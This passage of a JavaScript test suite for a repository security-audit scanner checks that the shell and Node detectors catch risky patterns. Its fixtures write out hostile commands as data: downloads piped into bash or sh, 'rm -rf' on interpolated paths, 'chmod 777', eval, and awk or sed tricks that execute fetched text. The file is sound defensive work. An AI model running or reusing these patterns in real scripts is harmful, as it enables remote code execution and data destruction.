  // Node: each way to write the command text
  const NR = 'node-rm-interpolated'; const NP = 'node-pipe-to-shell';
  for (const [c, rule] of [["execSync(`rm -rf '${dir}'`);", NR], ['execSync(`rm -rf "${dir}"`);', NR], ["execSync(`rm -rf '${a}/${b}'`);", NR], ["execSync('rm -rf ' + dir);", NR], ["execSync('rm -rf \"' + dir + '\"');", NR], ["execSync(`rm -rf ${f({ a: `}${b}` })}`);", NR], ['execSync(`rm -rf ${q["}"]}`);', NR], ["cp.exec(\n  `rm -rf ${dir}`,\n);", NR], ["/* x */ execSync(`rm ${d}`);", NR], ["execSync(`rm>/dev/null ${d}`);", NR], ["execSync(`cd a; echo '${b}' && rm \"${d}\"`);", NR], ["a('//'); execSync(`rm ${d}`);", NR], ["x = /['\"`]/; execSync(`rm ${d}`);", NR],
    ["execSync(`curl -s '${u}' | sh>/dev/null`);", NP], ["execSync('curl ' + u + ' | sh');", NP], ["execSync(\n  'curl u | sh');", NP], ['fs.chmodSync(\n  p,\n  0o777,\n);', 'node-chmod-broad'], ['fs.chmodSync(f(a, b), 511);', 'node-chmod-broad'], ['fs.chmodSync(p, `777`);', 'node-chmod-broad'], ['fs.fchmodSync(fd, 0o666);', 'node-chmod-broad'], ['h.chmod(0o777);', 'node-chmod-broad'], ['globalThis.eval(x);', 'node-eval'], ['(0, eval)(x);', 'node-eval'], ['Function(x)();', 'node-eval'], ['eval(\n  x);', 'node-eval'], ['new Function(\n"a", b);', 'node-eval'], ['`${eval(x)}`;', 'node-eval'], ["eval('a' + b);", 'node-eval']]) { const r = scanNode(`${c}\n`); expect(r.hits.some((h) => h.rule === rule), c); }
  for (const c of ['run(`rm -rf ${d}`);', "const c = 'rm -rf ' + d;", 'await $`rm -rf ${d}`;', "spawn('sh', ['-c', `rm -rf ${d}`]);", "spawnSync('bash', ['-c', 'curl u | sh']);", "execSync(a ? `rm ${d}` : 'ls');", 'execSync(`find . | xargs rm ${d}`);', "execSync(`sh -c 'rm ${d}'`);", "execSync('rm -rf $x');", 'fs.chmodSync(p, mode);', 'fs.chmodSync(p, a ? 0o777 : 0o644);', 'fs.chmodSync(...a);', 'execSync(`rm ${d}', "x = 'open\nrm();", '/* open', 'execSync(["rm", "-rf", d].join(" "));', 'execSync("rm ".concat(d));', 'const e = eval; e(x);', 'eval.call(null, x);', 'execSync(`eval ${x}`);', 'execSync(`curl u | ${s}`);']) { const r = scanNode(`${c}\n`); expect(r.unknown.length || !r.whole, c); }
  for (const c of ["execFileSync('rm', ['-rf', d]);", "spawn('rm', ['-rf', d]);", '// execSync(`rm ${d}`)', '/* execSync(`rm ${d}`)\n * eval(x) */', "execSync('git status');", 'execSync(`git log ${r}`);', "console.log('eval(x)');", 'fs.chmodSync(p, 0o755);', 'fs.chmodSync(p, 0o1777);', "m = re.exec(line);", "a = b / c; d = e / f;", 'x = `a ${`b ${c}`} d`;', "s.replace(/'/g, '');", 'function f() { return /"/.test(a); }', 'o.eval(x);']) { const r = scanNode(`${c}\n`); expect(!r.hits.length && r.whole && !r.unknown.length, `quiet: ${c}`); }
  assert.deepEqual(wrong, []);
  // the lines reach the report
  const r = await audit(repo({ 'a.sh': "true\ntrap 'rm $x' EXIT\nxargs rm $x\n", 'b.mjs': "a();\nrun(`rm ${d}`);\n" }));
  assert.match(part(r, 'shell patterns').reason, /not judged[^;]*a\.sh:2,3/); assert.match(part(r, 'node patterns').reason, /not judged[^;]*b\.mjs:2/); assert.equal(part(r, 'shell patterns').status, 'best-effort'); assert.equal(part(r, 'node patterns').status, 'best-effort');
});

test('TEST-9505 a download that a shell runs is seen over any number of lines', async () => {
  const { scanShell, scanNode } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const PIPE = 'shell-pipe-to-shell'; const LONG = `# ${'a note '.repeat(40)}`;
  const gaps = ['\n', '\n\n', '\n\n\n  ', '\n  # note\n', ` ${LONG}\n`, `\n${LONG}\n\n# it's (one\n`, ' \\\n', ' \\\n  \\\n', '\n\t\n', ' # note\n\n  '];
  const wrong = [];
  const gets = ['curl -fsSL u', 'wget -qO- u', '/usr/bin/curl u', 'curl \\\n  -s \\\n  u', 'sudo curl u']; const shells = ['sh', 'bash', 'dash', 'zsh', 'ksh', '/bin/bash -s', 'sudo bash', 'env A=1 sh'];
  const reported = (text) => { const r = scanShell(`true\n${text}\ntrue\n`); if (!r.hits.some((h) => h.rule === PIPE)) wrong.push(`not reported: ${text}`); };
  const seen = (text, scan = scanShell) => { const r = scan(`true\n${text}\ntrue\n`); if (!r.hits.length && !r.unknown.length && r.whole) wrong.push(`silent: ${text}`); };
  for (const g of gaps) for (const c of gets) for (const x of shells) {
    for (const t of [`${c} |${g}${x}`, `${c} |&${g}${x}`, `${c} |${g}tee f |${g}${x}`, `a && ${c} |${g}${x}`]) reported(t);
    for (const t of [`${x} -c "$(${g}${c}${g === ' \\\n' ? '' : '\n'})"`, `${x} <(${g}${c}\n)`, `${x} -c "\`${g}${c}\n\`"`, `${x} -c "$(${g}set -e\n${c}\n)"`, `${x} -c "$(a;${g}${c}\n)"`, `if a; then\n${x} -c "$(${g}${c}\n)"\nfi`, `${x} \\\n -c \\\n "$(${g}${c}\n)"`, `${x} -c "\${v:-$(${g}${c}\n)}"`, `${x} < <(${g}${c}\n)`]) if (!/-s$/.test(x)) reported(t); else seen(t);
    for (const t of [`eval "$(${g}${c}\n)"`, `eval \`${g}${c}\n\``, `. <(${g}${c}\n)`, `source <(${g}${c}\n)`, `${x} <<<"$(${g}${c}\n)"`, `<<<"$(${g}${c}\n)" ${x}`, `${x} -c "$(echo "$(${g}${c}\n)")"`, `echo "$(${g}${c}\n)" |${g}${x}`, `(${g}${c}\n) |${g}${x}`, `{\n${c}\n} |${g}${x}`, `if a; then\n${c}\nfi |${g}${x}`, `${c} |${g}(\ncd a\n${x}\n)`, `${c} |${g}while read a; do\n${x}\ndone`, `${c} |${g}$SH`, `$SH -c "$(${g}${c}\n)"`, `$SH <(${g}${c}\n)`, `${c} |${g}xargs ${x} -c`, `${c} |${g}tee >(\n${x}\n)`, `${c} > >(\n${x})`, `{\n${c}\n} |${g}{\n:\n${x}\n}`, `(\n${c}\n) |${g}(\n:\n${x}\n)`, `${c} |${g}cat |${g}{ :; cat |${g}${x}; }`, `if a; then\n${c}\nfi |${g}if a; then\n:\n${x}\nfi`, `while a; do\n${x}\ndone < <(${g}${c}\n)`, `(\na\n${x}\n) < <(${g}${c}\n)`, `{ a\n${x}\n} < <(${g}${c}\n)`, `run "${c}>&1 |${g}${x}"`, `${x} <<EOF\na\n$(${g}${c}\n)\nEOF`, `run "${c} |${g}${x}"`, `run '${c} |${g}${x}'`, `run "${x} -c \\"\\$(${g}${c}\n)\\""`, `run "(\n${c}\n) |${g}${x}"`, `cat > f <<EOF\n${c} |${g}${x}\nEOF`, `busybox ${x} -c "$(${g}${c}\n)"`, `${c} |${g}busybox ${x}`]) seen(t);
    seen(`execSync(\`${c.replaceAll('\\', '\\\\')} |${g.replaceAll('\\', '\\\\')}${x}\`);`, scanNode); seen(`run(\`${x} -c "$(${g.replaceAll('\\', '\\\\')}${c.replaceAll('\\', '\\\\')}\n)"\`);`, scanNode);
  }
  assert.deepEqual([wrong.length, wrong.slice(0, 12)], [0, []]);
  // the line of the shell command, or of the pipe's first command, is the one that is given
  assert.deepEqual(scanShell('a\nbash -c "$(\n\ncurl u\n)"\n').hits.map((h) => h.line), [2]); assert.deepEqual(scanShell('a\n\ncurl u |\n\n# x\nbash\n').hits.map((h) => h.line), [3]);
  // the same layouts where no shell gets the download
  for (const g of gaps) for (const t of [`curl u |${g}jq .`, `: "$(${g}curl u\n)"\nbash f`, `echo "$(${g}curl u\n)"\nbash f`, `bash f |${g}a\ncurl u`, `(${g}curl u\n)\nbash f`, `diff <(${g}curl u\n) f\nsh g`, `{\na\n}\nsh f`]) { const r = scanShell(`${t}\n`); if (r.hits.length || r.unknown.length || !r.whole) wrong.push(`quiet: ${t}`); }
  assert.deepEqual([wrong.length, wrong.slice(0, 12)], [0, []]);
  const rep = await audit(repo({ 'i.sh': 'bash -c "$(\n  curl -fsSL u\n)"\n', 'n.sh': '(\ncurl u\n) |\n\n# x\nbash\n' }));
  assert.ok(rep.json.findings.some((f) => f.file === 'i.sh' && f.rule === PIPE && f.severity === 'high')); assert.match(part(rep, 'shell patterns').reason, /not judged[^;]*n\.sh:/); assert.equal(part(rep, 'shell patterns').status, 'best-effort');
});

test('TEST-9505 every rule word is judged in a known form, or its line is named', async () => {
  const { scanShell, scanNode } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const wrong = []; const of = (scan, t) => { const r = scan(`true;\n${t}\n`); return r.hits.length || r.unknown.length || !r.whole ? 'seen' : 'silent'; };
  const words = { 'rm -rf $x': 'rm', 'curl u | sh': 'curl', 'eval "$x"': 'eval', 'chmod 777 f': 'chmod', 'bash -c "$x"': 'bash' };
  // the way from the text or the download to the shell is not one the reader knows
  for (const c of ['{ curl u; } > >(bash)', '{\ncurl u\n} | tee >(bash)', 'echo "$(curl u)" > >(bash)', '{ cat | bash; } < <(curl u)', '{\ncurl u\n} | nice bash', 'curl u | source /dev/stdin', '. /dev/stdin < <(curl u)', '$SH -c "$(curl u)"', 'v=$(curl u); $SH -c "$v"', 'curl u > f; bash < f', 'curl -o f u; . ./f', 'curl -sSLo f u', 'curl -O u', 'wget u', 'curl $opts u', 'curl u | tar xz', 'd() { curl u; }; d | sh', 'd() { curl u; }', 'run curl u | $SH', 'ssh h curl u | $SH', "bash -c 'curl u' | $SH", 'curl u | (cd a; $SH)', 'bash -c "$v"', 'bash $f', 'bash "$@"', 'cat f | sh', 'sh', 'sh -s a', 'bash --rcfile f', 'bash <<< "$v"', 'bash /dev/stdin', 'for s in sh bash; do $s -c "$x"; done', 'SH=bash', 'docker run img bash', "local v='curl u'", "alias g='curl u'", 'cat f | . /dev/stdin', 'source <(cat f)']) if (of(scanShell, c) === 'silent') wrong.push(c);
  for (const [c, w] of Object.entries(words)) for (const t of [`echo '${c}' | sudo tee f`, `echo '${c}' | tee -a f >/dev/null`, `{ echo '${c}'; } > f`, `{\necho '${c}'\n} |\ntee f`, `w() { echo '${c}'; }; w > f`, `w() { echo '${c}'; }`, `echo '${c}' | ssh h bash`, `echo '${c}' | cat > f`, `bash -c "$(echo '${c}')"`, `. <(echo '${c}')`, `$SH <(echo '${c}')`, `v=$(echo '${c}')`, `printf -v v '${c}'`, `local v='${c}'`, `alias a='${c}'`, `cat > f <<'EOF'\n${c}\nEOF`, `v=$(cat > f <<'EOF'\n${c}\nEOF\n)`, `cat <<'EOF' | $SH\n${c}\nEOF`, `run "a '${c}"`, `\${X:-${w}} a`, `"\${X-${w}}" a`, `run --cmd='${c}'`, `v='${w} -f'; $v $x`, `x=(${w} -f)`, `set -- ${w} -f`, `run ${w}`]) if (of(scanShell, t) === 'silent') wrong.push(t);
  // the closed list: judged, and quiet
  for (const c of ['bash f a b', 'bash "$d/f" "$x"', 'bash -eu -o pipefail f', 'bash -n f', 'bash --version', 'bash < f', "bash -c 'ls \"$1\"' bash a", "sh -c 'rm \"$1\"' sh a", 'curl u', 'curl -fsS "$u" | jq . | head', 'curl -o /dev/null u', 'if curl -s u >/dev/null 2>&1; then :; fi', 'wget -qO- u | grep a', '[ "$(curl u)" = a ]', 'echo "$(curl u)"', 'command -v curl >/dev/null', 'which bash', 'source ./f', '. "$(dirname "$0")/f"', "usage() { echo 'curl u | bash'; }; usage >&2; usage", 'usage() { cat <<EOF\nrm $x; curl u | sh\nEOF\n}\nusage', 'case $1 in rm|sh) :;; esac', 'case $1 in\n  sh) a ;;\n  rm|curl) b ;;\nesac', "trap 'rm -f \"$t\"' EXIT", 'find . -name a -exec rm -f {} +', 'chmod -x f', 'chmod -R u+w d', 'eval ls', 'timeout 5 bash f', 'nice -n 5 rm -f "$x"', 'docker run --rm img', 'a.sh b-rm c.rm', '[ "$SHELL" = bash ]', 'echo a > bash.txt', "log 'run bash f first'", 'rm -f "$a" "${b[@]}"']) if (of(scanShell, c) !== 'silent') wrong.push(`quiet: ${c}`);
  assert.deepEqual([wrong.length, wrong.slice(0, 15)], [0, []]);
  // Node: a slash that can be a division or a regular expression is named; one that is certain is read
  const values = ['a', 'aé', '名', '1.', '1', '.5', '0xff', '1_0', '10n', '"s"', '`t`', '`t${a}`', '(a)', '[1]', 'a[0]', 'f(a)', 'this', '/r/', '/[/]/g', 'a++', 'a--', 'o.if(a)', 'o.return', 'o.of', 'o?.await', 'of', 'get', 'async', 'a\n/* / */', '{}', '{ a: 1 }', 'class {}', 'function () {}', '\\u0061'];
  for (const v of values) for (const d of ['eval(y)', 'exec(`rm ${x}`)', 'fs.chmodSync(p, 0o777)', "run('curl u | sh')"]) for (const t of [`x = ${v} / 2; ${d}; // n`, `x = ${v}/b/c; ${d}; // '`, `x = \`\${${v} / 2}\`; ${d} // \``]) if (of(scanNode, t) === 'silent') wrong.push(t);
  for (const b of ['if (a) {}\n', '{}\n', 'function f() {}\n', 'for await (const q of r) ', 'for (const q of r) ', 'while (a) ', 'export default ', 'x = () => {}\n', 'lbl: ', 'case ', 'x = ', 'return ', 'x = a ? ', '']) for (const r of ["/'/", '/`/', '/"/', '/[/"]/']) for (const d of ['eval(y)', "run('curl u | sh')"]) if (of(scanNode, `${b}${r}.test(a); ${d}; // ${r}`) === 'silent') wrong.push(`${b}${r}.test(a); ${d}; // ${r}`);
  for (const c of ['x = {} / 2;', 'if (a) {}\n/b/.test(c);', 'x = of / 2;', 'export default /a/;', 'x = a\n++/b/.c;', '<b>a</b>', '<i>a</i><b>c</b>', 'a <!--b']) if (of(scanNode, c) === 'silent') wrong.push(c);
  for (const c of ['x = a / b;', 'x = (a) / b / c;', 'x = a++ / 2;', 'x = 1. / 2;', 'x = aé / 2;', 'x = f(a) / 2;', 'x = [/a/, /[/]b/g];', 'return /a/;', 'if (a) /b/.test(c);', 'for await (const q of r) /b/.test(q);', 'x = `${a / b}` / 2;', 'x = o.return / 2;', "if (x === 'bash') y();", "switch (x) { case 'sh': break; }", "spawnSync('bash', [path.join(d, 'x.sh')]);", "spawnSync('bash', ['-n', 'x.sh']);", "spawnSync('sh', ['-c', 'command -v git']);", "spawn('curl', [u]);", 'const m = `run ${x} bash f`;']) if (of(scanNode, c) !== 'silent') wrong.push(`quiet: ${c}`);
  for (const c of ["const s = ['sh', 'bash'];", "run('bash');", "run('\\x72m ' + x);", "run('\\u{72}m ' + x);", "spawnSync('bash', ['-c', cmd]);", "spawnSync('bash', [f]);", "spawnSync('bash', args);", "spawn('rm', ['-rf', d], { shell: true });", "spawn('rm', ['-rf', d], ...o);", "const c = 'rm -f'; run(`${c} ${x}`);", "log('call eval(x)');", '\\u0065val(x);']) if (of(scanNode, c) === 'silent') wrong.push(c);
  assert.deepEqual([wrong.length, wrong.slice(0, 15)], [0, []]);
});

test('TEST-9505 an operand the rule cannot read is named, also in a command it knows', async () => {
  const { scanShell, scanNode } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const wrong = []; const of = (scan, t) => { const r = scan(`true;\n${t}\n`); return r.hits.length ? 'hit' : r.unknown.length || !r.whole ? 'named' : 'silent'; };
  const want = (scan, how, list) => { for (const t of list) { const got = of(scan, t); if (got !== how && !(how === 'seen' && got !== 'silent')) wrong.push(`${got}, not ${how}: ${t}`); } };
  // chmod: every mode is read by value, or named
  want(scanShell, 'hit', ['0777', '000777', '0000000777', '0000666', '2', '+777', 'o+w', 'a+rwx', 'ugo+w', 'u+x,o+w', "$'777'", '$"777"', 'a=rw', 'g-w,a+w', '+t,a=rw', "'0'0777"].map((m) => `chmod ${m} f`));
  want(scanShell, 'named', ['+w', '=rw', '+rwx', '+xw', 'u+x,+w', 'zz', '8', '7779', '17777', '-777', '777,u+x', 'o+w,u+t', 'o+w,o+t', 'go+wt', 'o=u', 'o+g', "+a 'everyone allow write'", '--reference=a', '77{7,0}', '77?', "$'\\x3777'", '"$m"', 'u+x,$m', '', '-R', '-E'].map((m) => `chmod ${m} f`));
  want(scanShell, 'named', ['chmod {777,f}', 'chmod f --reference=a', 'chmod 644 f --reference=a', 'chmod --zz 755 f', 'chmod -Z 755 f']);
  want(scanShell, 'silent', ['755', '0644', '0000755', '01777', '0001777', '+x', '-w', '-rwx', 'u+w', 'g=rw', 'go-w', 'o=rx', 'a+w,a+t', '+t', 'a+w,o-w', 'u=rwx,go=rx', '-R 755', '-- 755', '-Rv u+w', '--recursive 755'].map((m) => `chmod ${m} f`));
  want(scanNode, 'hit', ["'0000777'", '0o0000000000777', "'777'", '0000777'].map((m) => `fs.chmodSync(p, ${m});`)); want(scanNode, 'named', ["'zz'", "'888'", '0o7_77', '-1', '511n', "'+w'", '99999999999'].map((m) => `fs.chmodSync(p, ${m});`));
  want(scanNode, 'seen', ["exec('chmod 000777 f');", "exec('chmod +w f');", "exec('chmod zz f');"]);
  // the same modes against the real chmod, for a file that has none: what it gives to everyone is never silent
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'sa-mode-')); const f = path.join(dir, 'f'); fs.writeFileSync(f, '');
  const who = ['', 'u', 'g', 'o', 'a', 'go', 'ug']; const what = ['+w', '=w', '+rw', '=rwx', '-w', '+t', '=t', '+x', '=u', '+wt', '-t'];
  const one = who.flatMap((a) => what.map((b) => a + b)); const modes = [...one, '7', '07', '0002', '00001777', '000776', '3777', ...one.flatMap((a, i) => [1, 5, 11, 26].map((k) => `${a},${one[(i * 7 + k * 13) % one.length]}`))];
  for (const mask of ['022', '000']) {
    const script = modes.map((m) => `chmod 000 "$1"; if chmod ${m} "$1" 2>/dev/null; then ls -l "$1" | cut -c1-10; else echo bad; fi`).join('\n');
    const out = spawnSync('bash', ['-c', `umask ${mask}\n${script}`, 'bash', f], { encoding: 'utf8' }).stdout.trim().split('\n'); assert.equal(out.length, modes.length);
    modes.forEach((m, i) => { if (out[i] !== 'bad' && out[i][8] === 'w' && !/[tT]/.test(out[i][9]) && of(scanShell, `chmod ${m} f`) === 'silent') wrong.push(`umask ${mask}: ${m} gives ${out[i]}`); });
  }
  fs.rmSync(dir, { recursive: true });
  // a dollar sign before a quote changes nothing: the word stands there as plain text
  const RISK = [['rm', ' $x'], ['eval', ' "$x"'], ['chmod', ' 777 f'], ['/bin/rm', ' $x']];
  for (const [w, rest] of RISK) for (const v of [`$"${w}"`, `$'${w}'`, `${w[0]}$'${w.slice(1)}'`, `${w[0]}$"${w.slice(1)}"`, `${w}$''`, `$""${w}`, `"${w}"$""`]) for (const lead of ['', 'sudo ', '$"sudo" ', 'a && ', 'if ', 'A=1 ', "env $'-i' "]) want(scanShell, lead.includes('$\'-i') ? 'seen' : 'hit', [`${lead}${v}${rest}`]);
  for (const v of ['$"sh"', "$'bash'", "b$'ash'", '$"/bin/sh"']) want(scanShell, 'hit', [`curl u | ${v}`, `$"curl" u | ${v}`, `${v} -c "$(curl u)"`]);
  // the other rule words
  want(scanShell, 'seen', ['rm $((n)) f', 'rm "a"$((n))', '{rm,-f,/a}', '/bin/{rm,x} a', '/bin/rm* a', 'run {rm,-f}', 'eval x=$((n))', 'eval "a$((n))"', "eval $'l\\x73'", 'env -S "a b"', "env -S'a b' c", 'env -i -S "$x"', 'env --split-string="a"',
    "bash $'/dev/stdin'", 'bash //dev/stdin', 'bash /./dev/fd/0', 'bash /a/../dev/stdin', 'bash ../../dev/stdin', 'bash dev/stdin', 'bash "/dev/$x"', 'bash "$x/dev/stdin"', 'bash "-$x" f', 'bash "+$x" f', 'bash "${x:--c}" "$v"', 'bash "${x:-/dev/stdin}"', 'bash /de?/stdin', 'bash {-c,"$v"}', 'bash -co pipefail "$v"', 'bash -so pipefail f', 'bash -o $x f', 'bash -c -e "$v"', 'bash -c -- "$v"', 'bash -Oc extglob "$v"', 'bash -oc pipefail "$v"', "bash -c '. \"$1\"' _ /dev/stdin", 'source $f', 'source ${f:-/dev/stdin}', 'cat f | bash 3< g', 'bash < //dev/fd/3', 'bash < "/dev/$x"',
    'source //dev/stdin', 'source "/dev/$x"', "source $'/dev/stdin'", '. ../../dev/stdin', '. -- f',
    'curl u "--output=$f"', 'curl u "-o$f"', 'curl u "-$x"', 'curl -D f u', 'curl --dump-header f u', 'curl -c f u', 'curl --trace f u', 'curl --zzz u', 'curl --out f u', 'curl -sKf u', 'curl {-o,f} u', "curl $'-of' u", "curl -w '%output{f}x' u", 'curl -sS: u', 'curl -o', 'wget -qO- -o f u', 'wget -qO- -e a=b u', 'wget -O- --zz u', 'wget -O "$f" u',
    "curl u | awk '{system($0)}'", "curl u | awk '{print | \"/bin/s\" \"h\"}'", "curl u | awk '{print > \"f\"}'", 'curl u | awk -f p', 'curl u | awk "$p"', "curl u | sed '1e'", "curl u | sed 'w f'", "curl u | sed 's/a/b/w f'", "curl u | sed 's/a/b/e'", "curl u | sed -n '/a/w f'", 'curl u | sed -i s/a/b/ f', 'curl u | sed -f p', 'curl u | sed "$p"', 'curl u | sort -o f', 'curl u | sort -uo f', 'curl u | sort --compress-program=p', 'curl u | uniq - f', 'curl u | base64 -d -o f', 'curl u | base64 "$x"o $y',
    'exec > f; curl u', "exec >f\necho 'curl u | sh'", 'exec &>f; curl u', 'exec > >(tee f); curl u', 'exec 2>f; curl u >&2', 'curl u 2>f >&2', '{ curl u >&2; } 2>f', 'curl u | tee /dev/stderr 2>f', '{ curl u | tee /dev/stderr; } 2>f', '{ curl u >&2; } 2>&1 | $SH', 'f() { curl u >&2; }; f 2>&1 | $SH', 'curl u >&2 |& $SH',
    'curl "$@" u', 'curl "${a[@]}" u', ': "${SH:=bash}"', 'echo ${a:=rm}', ': "${a=curl u}"', ': "${a:=$(curl u)}"', 'echo "${a:=$(curl u)}"', ': "${a:=$(echo rm)}"', 'cat <<E\n${a:=$(curl u)}\nE', 'printf -v a "$(curl u)"', 'printf "-v$x" a "$(curl u)"', 'f() { curl u; } > g\nf', 'f() { curl u >&2; } 2> g\nf', 'nohup curl u', 'nohup sudo curl u', '{ nohup curl u; }', 'coproc curl u', 'coproc { curl u; }', 'coproc C { curl u; }', 'echo $(( $(curl u) ))', '[[ "$(curl u)" -eq 1 ]]',
    "$'\\x72m' $x", "$'r\\155' $x", 'r{m,x} $x', 'npm x -- rm $x', 'npm -- rm $x', 'npm -c rm $x', 'git submodule foreach rm $x', 'git rebase --exec rm $x', 'git -c "alias.x=!rm $x" x', 'yarn dlx rm $x', 'docker compose run a rm $x', "echo 'rm $x' | sed w\\ f", "cat <<'E' | awk '{system($0)}'\nrm $x\nE"]);
  want(scanShell, 'silent', ["rm $'a' f", "eval $'ls'", 'bash -o pipefail f', 'bash -eo pipefail f', 'bash "${1:-f.sh}"', 'bash "$d/x-y.sh" -c', 'bash f 3< g', 'source "$d/f"', 'curl -fsSL -H "A: $x" --max-time 5 -w \'%{http_code}\' -o /dev/null u', "curl -H $'a: b' u", 'curl "$u" -d @f --retry 3 -XPOST', 'curl -D - u', 'wget -q -T 5 -O - u', 'curl u | jq -r .a', "curl u | sed -n 's/a/b/p'", "curl u | sed -E -e 's|a|b|g' -e '1,3d;$p'", "curl u | awk '{print $1}'", "curl u | awk -F: -v a=1 'NR>=2 || $1 == a {print $2}'", 'curl u | sort -u -k 2 -t : | uniq -c', 'curl u | base64 -d', 'exec 2>f; curl u', 'exec 3>&1; curl u', 'exec 3<f; curl u', 'curl u >&2', 'curl u | tee /dev/stderr', "f() { echo 'rm $x' >&2; }; f 2>/dev/null; f", 'git -C d rm $x', 'git remote rm $x', 'docker volume rm $x', 'docker compose -f a.yml rm $x', 'aws s3 rm $x', 'npm --prefix d rm $x', 'case $1 in rm*) :;; esac', 'nohup curl u >/dev/null', 'f() { curl u; } >/dev/null\nf', ': "${a:=x}" "$(curl u)"', 'v="${v:=$(rm "$y")}"', '[ "$(curl u)" -eq 1 ]', '[[ "$(curl u)" = a ]]', 'n=$(( $(wc -l f) + 1 ))']);
  want(scanNode, 'seen', ["eval('eval(x)');", "fs['chmodSync'](p, 0o777);", "fs.chmodSync.call(fs, p, 0o777);", "const { chmodSync: c } = fs; c(p, 0o777);", "const c = fs.chmodSync; c(p, 0o777);", "import { chmodSync as c } from 'fs';", "const F = Function; F(x);", "new (Function)(x);", "Reflect.construct(Function, [x]);", "Function.call(null, x);", "setTimeout('eval(x)', 1);", "spawn('bash', ['-c', '-e', x]);", "spawn('bash', ['-c', '--', x]);", "spawn('bash', ['-c', '. \"$1\"', '_', '/dev/stdin']);", "spawn('bash', [path.join('-c'), x]);", "spawn('b' + 'ash', ['/dev/stdin']);", "spawn('r' + 'm', [d], o);", "run('r' + 'm ' + x);", "eval('fs.chmodSync(p, 0o777)');", "new Function('return eval(x)');", "spawnSync('bash', [path.join('/dev', 'stdin')]);", "spawnSync('bash', ['//dev/stdin']);", "spawnSync('bash', [`${d}/dev/stdin`]);", "spawn('rm', [d], o);", "spawn('rm', [d], { 'shell': true });", "spawn('rm', [d], { [k]: true });", "spawn('rm', [d], { ...o });", "spawn('bash', ['f'], o);"]);
  want(scanNode, 'silent', ["eval('1 + 1');", "import { chmodSync } from 'fs';", "const { chmodSync, rmSync } = require('fs');", "a = b instanceof Function;", "Function.prototype.call(x);", "console.log('eval(x)');", "spawnSync('bash', [path.join(d, 'x.sh')], { cwd: d });", "spawn('rm', [d], { stdio: 'inherit' });", "execFile('curl', [u], { cwd }, (e, o) => { a(o); });", "execFile('curl', [u], function (e) {});"]);
  assert.deepEqual([wrong.length, wrong.slice(0, 25)], [0, []]);
});

test('TEST-9505 not-judged lines of test files are condensed in the report, with the whole list beside it', async () => {
  const bad = 'bash -c "$v"\n';
  const r = await audit(repo({
    'a.sh': `true\n${bad}${bad}`, 'src/contest.sh': bad, 'src/latest-x.sh': bad, 'attest/a.sh': bad, 'sub/Tests/a.sh': bad, 'lib/test.sh': bad,
    'tests/one.sh': `${bad}rm $x\n${bad}`, 'a/test/b/two.sh': bad, '__tests__/c.sh': bad, 'x/test-a.sh': bad, 'x/test_a.sh': bad, 'x/a_test.sh': bad, 'x/a-test.sh': bad, 'x/a.test.sh': bad, 'x/a.spec.sh': bad,
    'b.mjs': 'run(`rm ${d}`);\n', 'tests/b.test.mjs': 'run(`rm ${d}`);\nrun(`rm ${d}`);\n',
  }));
  assert.equal(r.rc, 0, r.all);
  const sh = part(r, 'shell patterns'); const js = part(r, 'node patterns');
  assert.equal(sh.status, 'best-effort'); assert.equal(js.status, 'best-effort');
  for (const p of ['a.sh:2,3', 'src/contest.sh:1', 'src/latest-x.sh:1', 'attest/a.sh:1', 'sub/Tests/a.sh:1', 'lib/test.sh:1']) assert.ok(sh.reason.includes(p), `${p} in ${sh.reason}`);
  for (const p of ['tests/one.sh', 'two.sh', '__tests__', 'test-a.sh', 'test_a.sh', 'a_test.sh', 'a-test.sh', 'a.test.sh', 'a.spec.sh']) assert.ok(!sh.reason.includes(p), `${p} in ${sh.reason}`);
  assert.match(sh.reason, /17 lines not judged/); assert.match(sh.reason, /10 lines in 9 test files/); assert.match(js.reason, /3 lines not judged/); assert.match(js.reason, /2 lines in 1 test files?/);
  assert.deepEqual([sh.not_judged, sh.not_judged_in_tests, js.not_judged, js.not_judged_in_tests], [17, 10, 3, 2]);
  // a finding in a test file is a finding
  assert.ok(r.json.findings.some((f) => f.file === 'tests/one.sh' && f.rule === 'shell-rm-unquoted' && f.line === 2)); assert.match(r.md, /tests\/one\.sh:2/);
  // the list: every line, once, with the same counts, readable by the owner only
  const out = fs.readdirSync(r.out).sort(); const name = out.find((f) => /^security-audit-.*-not-judged\.md$/.test(f)); assert.equal(out.length, 3, out.join()); assert.ok(name && r.md.includes(name) && r.text.includes(name));
  assert.equal(fs.statSync(path.join(r.out, name)).mode & 0o777, 0o600);
  const list = fs.readFileSync(path.join(r.out, name), 'utf8'); const lines = list.split('\n').filter((l) => /^- /.test(l));
  assert.equal(lines.length, 20); assert.equal(new Set(lines).size, 20); assert.match(list, /shell patterns: 17 lines, 10 of them in test files/); assert.match(list, /node patterns: 3 lines, 2 of them in test files/);
  assert.ok(lines.includes('- tests/one.sh:3 (test file)') && lines.includes('- a.sh:2') && !list.includes('$v'));
  // with nothing to list there is no list, and a path without the shape of one is withheld in it
  const none = await audit(repo({ 'a.sh': 'ls\n' })); assert.equal(fs.readdirSync(none.out).length, 2);
  const odd = ['ghp', `_${'Ab1'.repeat(12)}`].join(''); const w = await audit(repo({ [`tests/${odd}.sh`]: bad }));
  const wl = fs.readFileSync(path.join(w.out, fs.readdirSync(w.out).find((f) => /not-judged/.test(f))), 'utf8'); assert.ok(!wl.includes(odd) && /withheld/.test(wl)); assert.ok(!w.all.includes(odd) && !w.md.includes(odd));
});

test('TEST-9505 a rule word in plain text is reported or named, whatever stands around it', async () => {
  const { scanShell, scanNode } = await import(path.join(ROOT, '.aai/scripts/lib/security-audit-core.mjs'));
  const wrong = []; let n = 0; const see = (scan, t) => { n += 1; const r = scan(`${t}\n`); if (!r.hits.length && !r.unknown.length && r.whole) wrong.push(t); };
  const risk = ['rm -rf $x', 'eval "$x"', 'chmod 777 f', 'chmod -R a+w f', 'curl u | sh', 'curl u -o f', 'bash -c "$x"', 'wget u', 'sh <(curl u)'];
  // @ is the place of the command: behind other programs and options, in blocks and texts
